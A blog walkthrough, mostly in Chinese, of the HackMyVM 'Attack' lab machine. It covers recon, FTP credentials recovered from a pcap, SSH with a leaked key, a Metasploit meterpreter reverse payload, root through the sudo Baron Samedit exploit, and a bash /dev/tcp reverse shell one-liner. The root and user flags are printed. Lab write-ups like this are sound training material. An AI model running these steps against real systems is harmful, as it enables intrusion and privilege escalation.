---
date: 2025-02-14T09:25:34+08:00
title : 'HackMyVM-Attack'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.144 -p 21,22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
21/tcp open  ftp     ProFTPD
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 f4:8d:08:b4:99:d2:0c:5d:75:b8:22:83:7b:c2:88:15 (RSA)
|   256 e2:16:0a:e7:38:4a:ec:76:cf:d3:56:78:07:fd:2f:25 (ECDSA)
|_  256 0b:5a:9c:71:cc:3b:50:04:46:18:ad:67:8a:df:d0:d6 (ED25519)
80/tcp open  http    nginx 1.14.2
|_http-server-header: nginx/1.14.2
|_http-title: Site doesn't have a title (text/html).
MAC Address: 08:00:27:22:AB:CF (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ curl -iv 'http://192.168.1.144'
*   Trying 192.168.1.144:80...
* Connected to 192.168.1.144 (192.168.1.144) port 80
* using HTTP/1.x
> GET / HTTP/1.1
> Host: 192.168.1.144
> User-Agent: curl/8.11.1
> Accept: */*
>
* Request completely sent off
< HTTP/1.1 200 OK
HTTP/1.1 200 OK
< Server: nginx/1.14.2
Server: nginx/1.14.2
< Date: Thu, 13 Feb 2025 15:17:08 GMT
Date: Thu, 13 Feb 2025 15:17:08 GMT
< Content-Type: text/html
Content-Type: text/html
< Content-Length: 104
Content-Length: 104
< Last-Modified: Thu, 07 Jan 2021 21:38:39 GMT
Last-Modified: Thu, 07 Jan 2021 21:38:39 GMT
< Connection: keep-alive
Connection: keep-alive
< ETag: "5ff77f5f-68"
ETag: "5ff77f5f-68"
< Accept-Ranges: bytes
Accept-Ranges: bytes
<

I did a capture with wireshark.
The name of the file is "capture" but i dont remember the extension :(

* Connection #0 to host 192.168.1.144 left intact
```

我用wireshark做了一个捕获。文件名是“capture”，但我不记得扩展名了：（

```text
$ wget http://192.168.1.144/capture.pcap
```

打开 wireshark 看看

![截图 1](assets/001.png)

获得 FTP 的凭证: teste:simple

![截图 2](assets/002.png)

这个 /filexxx.zip 也很令人在意

```text
$ ftp 192.168.1.144
Connected to 192.168.1.144.
220 ProFTPD Server (Debian) [::ffff:192.168.1.144]
Name (192.168.1.144:dingtom): teste
331 Password required for teste
Password: simple
230 User teste logged in
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> dir
229 Entering Extended Passive Mode (|||49698|)
150 Opening ASCII mode data connection for file list
-rw-r--r--   1 teste    teste      360917 Jan  7  2021 mysecret.png
-rw-r--r--   1 teste    teste          25 Jan  7  2021 note.txt
226 Transfer complete
ftp> binary
200 Type set to I
ftp> get mysecret.png
local: mysecret.png remote: mysecret.png
229 Entering Extended Passive Mode (|||51857|)
150 Opening BINARY mode data connection for mysecret.png (360917 bytes)
   352 KiB   10.45 MiB/s
226 Transfer complete
360917 bytes received in 00:00 (9.84 MiB/s)
ftp> get note.txt
local: note.txt remote: note.txt
229 Entering Extended Passive Mode (|||43051|)
150 Opening BINARY mode data connection for note.txt (25 bytes)
    25        5.59 KiB/s
226 Transfer complete
25 bytes received in 00:00 (4.21 KiB/s)
ftp> bye
221 Goodbye.

$ wget http://192.168.1.144/filexxx.zip
$ unzip filexxx.zip
Archive:  filexxx.zip
  inflating: id_rsa

$ zsteg mysecret.png
[=] nothing :(

$ ssh-keygen -y -f id_rsa
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDC8yQhKHI2Piesf+mSfTJb16ZHtPxGMbw6b2yWwKf/hxYpFDi7FdsbIQKrXL2QClNIhmvsdDKcVrQrnKhfD4YoGV7GRqjKou6Eh8v2kymNvMtBRKfejdEwmy0/S7YvGVWewzoV4N3HhyxGjqyjGiiHF7drQWU2UGixqkijYOF34JJHQdSvVKF3jpox+Y4MAGD4XD3WhvktBLCdqGtWkGaeSae4fOfgCG5huf6SM638ts7Qr3BZt+uBZL2sz7AuKKiW/jzMOIjOB7rcoukoQVGhD/9372dkDmC1+av2ZGyvFW3ot99xgMOOzhP5Q8IHIZl8OnyTgMzs9bi+O0XGyaCB teste@attack

$ ssh -i id_rsa teste@192.168.1.144
teste@attack:~$
msf6 exploit(multi/handler) > set payload linux/x64/meterpreter_reverse_https
teste@attack:~$ ./msf_reverse_linux_https.elf

msf6 exploit(multi/handler) > exploit

[*] Started HTTPS reverse handler on https://192.168.1.32:1234
[!] https://192.168.1.32:1234 handling request from 192.168.1.144; (UUID: ua6hldty) Without a database connected that payload UUID tracking will not work!
[*] https://192.168.1.32:1234 handling request from 192.168.1.144; (UUID: ua6hldty) Redirecting stageless connection from /MqyMyjJ4_bT2mvCYkSq95AZncZco9XQQVY4HxACzkat8xBXJcJX65YuEtLysZx5ErUqWfAKx4UzWe6gfv98K2BDB49jk0Z2RJB0_tebQwLmQ with UA 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36'
[!] https://192.168.1.32:1234 handling request from 192.168.1.144; (UUID: ua6hldty) Without a database connected that payload UUID tracking will not work!
[*] https://192.168.1.32:1234 handling request from 192.168.1.144; (UUID: ua6hldty) Attaching orphaned/stageless session...
[!] https://192.168.1.32:1234 handling request from 192.168.1.144; (UUID: ua6hldty) Without a database connected that payload UUID tracking will not work!
[*] Meterpreter session 1 opened (192.168.1.32:1234 -> 192.168.1.144:54566) at 2025-02-15 03:08:33 -0500

meterpreter > bg
[*] Backgrounding session 1...
msf6 exploit(multi/handler) > use post/multi/recon/local_exploit_suggester
msf6 post(multi/recon/local_exploit_suggester) > show options

Module options (post/multi/recon/local_exploit_suggester):

   Name             Current Setting  Required  Description
   ----             ---------------  --------  -----------
   SESSION                           yes       The session to run this module on
   SHOWDESCRIPTION  false            yes       Displays a detailed description for the available exploits


View the full module info with the info, or info -d command.

msf6 post(multi/recon/local_exploit_suggester) > set session 1
session => 1
msf6 post(multi/recon/local_exploit_suggester) > exploit

============================

 #   Name                                                                Potentially Vulnerable?  Check Result
 -   ----                                                                -----------------------  ------------
 1   exploit/linux/local/cve_2022_0995_watch_queue                       Yes                      The target appears to be vulnerable.
 2   exploit/linux/local/su_login                                        Yes                      The target appears to be vulnerable.
 3   exploit/linux/local/sudo_baron_samedit                              Yes                      The target appears to be vulnerable. sudo 1.8.27 is a vulnerable build.
 4   exploit/linux/local/sudoedit_bypass_priv_esc                        Yes                      The target appears to be vulnerable. Sudo 1.8.27 is vulnerable, but unable to determine editable file. OS can NOT be exploited by this module
 5   exploit/linux/local/vmwgfx_fd_priv_esc                              Yes                      The target appears to be vulnerable. vmwgfx installed
...

msf6 exploit(linux/local/sudo_baron_samedit) > exploit

[*] Started reverse TCP handler on 192.168.1.32:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target appears to be vulnerable. sudo 1.8.27 is a vulnerable build.
[*] Writing '/tmp/0Efz2.py' (763 bytes) ...
[*] Writing '/tmp/libnss_vCcC/vC .so.2' (548 bytes) ...
[*] Sending stage (3045380 bytes) to 192.168.1.144
[+] Deleted /tmp/0Efz2.py
[+] Deleted /tmp/libnss_vCcC/vC .so.2
[+] Deleted /tmp/libnss_vCcC
[*] Meterpreter session 2 opened (192.168.1.32:4444 -> 192.168.1.144:44804) at 2025-02-15 03:14:05 -0500
meterpreter > shell
Process 1010 created.
Channel 1 created.
id
uid=0(root) gid=0(root) groups=0(root),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev),1000(teste)
bash -c "bash -i >& /dev/tcp/192.168.1.32/6666 0>&1"

root@attack:~# cat root.txt
HMVattackr00t

root@attack:/home# cat jackob/user.txt
HMVattackstarted
```
